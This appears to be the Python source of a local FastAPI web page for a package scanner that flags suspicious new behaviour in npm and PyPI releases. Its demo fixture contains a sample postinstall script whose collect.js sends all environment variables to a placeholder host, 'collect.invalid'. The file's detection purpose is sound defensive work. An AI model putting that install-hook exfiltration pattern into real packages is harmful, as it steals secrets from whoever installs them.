# ruff: noqa: E501  (markup reads better unwrapped)
"""Local web page for scanning a release. Packages are read in memory: never installed or run."""

from html import escape
from typing import Annotated

from fastapi import FastAPI, File, Form, UploadFile
from fastapi.responses import HTMLResponse
from starlette.middleware.trustedhost import TrustedHostMiddleware

from .archive import read_archive
from .package import build_graph
from .registry import MAX_BYTES
from .report import THRESHOLD, analyze
from .ui import frame, stat

# A made-up, inert pair of releases for the demo button. The text is only ever parsed, never executed.
DEMO_OLD = {"package.json": '{"name": "demo-lib"}', "index.js": "module.exports = (a, b) => a + b;\n"}
DEMO_NEW = DEMO_OLD | {
    "package.json": '{"name": "demo-lib", "scripts": {"postinstall": "node collect.js"}}',
    "collect.js": "const https = require('https');\nconst data = JSON.stringify(process.env);\n"
    "const req = https.request({host: 'collect.invalid', method: 'POST'});\nreq.write(data);\nreq.end();\n",
}
CSS = """
.forms{display:grid;grid-template-columns:repeat(auto-fit,minmax(17rem,1fr));gap:.75rem}.forms .card{margin:0}
.forms label{display:block;font-size:.8rem;color:var(--muted);margin:.5rem 0 .2rem}.forms input,.forms select{width:100%}
.forms button{margin-top:.75rem}
.verdict{font-size:1.4rem;font-weight:700}
.bar{position:relative;height:.8rem;border-radius:99px;background:var(--line);margin:.8rem 0 1.4rem}
.bar i{display:block;height:100%;border-radius:99px;background:var(--ok)}.bar.bad i{background:var(--bad)}
.bar b{position:absolute;top:-4px;bottom:-4px;width:2px;background:var(--ink)}
.bar small{position:absolute;top:.9rem;transform:translateX(-50%);color:var(--muted)}
.flow{display:flex;gap:.5rem;align-items:center;flex-wrap:wrap}
.node{border:1.5px solid var(--line);border-radius:.6rem;padding:.3rem .7rem;font-weight:600}
.node.from{border-color:var(--warn)}.node.to{border-color:var(--bad)}
.arrow{flex:0 0 3.5rem;height:2px;background:linear-gradient(90deg,var(--warn),var(--bad));position:relative;overflow:visible}
.arrow::after{content:'';position:absolute;top:-3px;width:8px;height:8px;border-radius:50%;background:var(--bad);animation:run 1.4s linear infinite}
@keyframes run{from{left:0}to{left:100%}}
"""
NAMES = {"env": "Environment variables", "secret_file": "Credential file", "host_info": "Machine details",
         "network": "Network", "decoded": "Hidden/encoded data", "exec": "Shell command", "eval": "Run as code",
         "write": "File write"}


def forms() -> str:
    return (
        "<div class=forms><form class=card method=post action=/registry><b>Scan a published release</b>"
        "<label>Registry</label><select name=ecosystem><option>npm</option><option value=pypi>PyPI</option></select>"
        "<label>Package name</label><input name=name required maxlength=200 placeholder='chalk'>"
        "<label>Version (latest if empty)</label><input name=version maxlength=50><button>Scan</button></form>"
        "<form class=card method=post action=/upload enctype=multipart/form-data><b>Compare two archives</b>"
        "<label>New release (.tgz, .tar.gz, .whl, .zip)</label><input type=file name=release required>"
        "<label>Previous release (optional, strongly recommended)</label><input type=file name=previous>"
        "<button>Scan</button></form>"
        "<form class=card method=post action=/demo><b>Try the demo</b><p class=muted>A tiny made-up library whose "
        "new version adds an install script that sends environment variables away.</p><button>Run demo</button></form></div>"
    )


def result(report: dict, title: str, compared: int) -> str:
    bad = report["suspicious"]
    score, top = report["score"], max(report["score"], THRESHOLD * 2)
    findings = ""
    for f in report["findings"]:
        source, sink = f["rule"].split("-to-")
        findings += (
            f"<div class=card><div class=flow><span class='node from'>{NAMES[source]}</span><span class=arrow></span>"
            f"<span class='node to'>{NAMES[sink]}</span><span class='badge {'warn' if f['phase'] == 'install' else ''} right'>"
            f"{f['phase']}</span><span class=badge>weight {f['weight']:.2f}</span></div>"
            f"<div class=muted>{escape(f['file'])}: {escape(f['message'])}</div></div>"
        )
    verdict = "Suspicious: review before installing" if bad else "Not flagged"
    history = f"compared with {compared} earlier release(s)" if compared else "no earlier release to compare with"
    findings = findings or "<div class='card empty'>No new source-to-sink behaviour was found.</div>"
    return (
        f"<h2>Result</h2><div class=card><div class=row><span class='verdict'>{escape(title)}</span>"
        f"<span class='badge {'bad' if bad else 'ok'}'>{verdict}</span></div>"
        f"<div class=muted>{history}. A package that is not flagged is not proven safe.</div>"
        f"<div class='bar {'bad' if bad else ''}'><i style='width:{score / top:.0%}'></i>"
        f"<b style='left:{THRESHOLD / top:.0%}'></b><small style='left:{THRESHOLD / top:.0%}'>threshold {THRESHOLD:g}</small></div>"
        "</div><div class=stats>" + stat(f"{score:.1f}", "risk score", "bad" if bad else "ok")
        + stat(len(report["findings"]), "new behaviours") + stat(report["unparsed_files"], "files not parsed")
        + f"</div><h2>What it does now</h2>{findings}"
    )


def page(extra: str = "") -> str:
    return frame(forms() + extra, extra_css=CSS)


def scan(files: dict, history: list[dict], title: str) -> str:
    report = analyze(build_graph(files), [build_graph(h) for h in history] if history else None)
    return page(result(report, title, len(history)))


def failed(error: Exception) -> HTMLResponse:
    return HTMLResponse(page(f"<div class='note bad'>Could not scan: {escape(str(error))}</div>"), status_code=400)


def create_app(load=None) -> FastAPI:
    if load is None:
        from .cli import load
    app = FastAPI(title="PkgSentinel")
    app.add_middleware(TrustedHostMiddleware, allowed_hosts=["127.0.0.1", "localhost", "testserver"])

    @app.get("/", response_class=HTMLResponse)
    def home():
        return page()

    @app.post("/demo", response_class=HTMLResponse)
    def demo():
        return scan(DEMO_NEW, [DEMO_OLD], "demo-lib 1.0.1")

    @app.post("/registry", response_class=HTMLResponse)
    def registry(ecosystem: Annotated[str, Form(pattern="^(npm|pypi)$")], name: Annotated[str, Form(max_length=200)],
                 version: Annotated[str, Form(max_length=50)] = ""):
        target = f"{ecosystem}:{name.strip()}" + (f"@{version.strip()}" if version.strip() else "")
        try:
            files, history = load(target, 3)
        except Exception as error:  # network, bad name, missing version, bad archive
            return failed(error)
        return scan(files, history, target)

    @app.post("/upload", response_class=HTMLResponse)
    def upload(release: Annotated[UploadFile, File()], previous: Annotated[UploadFile | None, File()] = None):
        try:
            blobs = []
            for part in (release, previous):
                if part is not None and part.filename:
                    blob = part.file.read(MAX_BYTES + 1)
                    if len(blob) > MAX_BYTES:
                        raise ValueError("file too large")
                    blobs.append(read_archive(blob))
            return scan(blobs[0], blobs[1:], release.filename or "upload")
        except Exception as error:  # hostile or broken archives raise many types
            return failed(error)

    return app
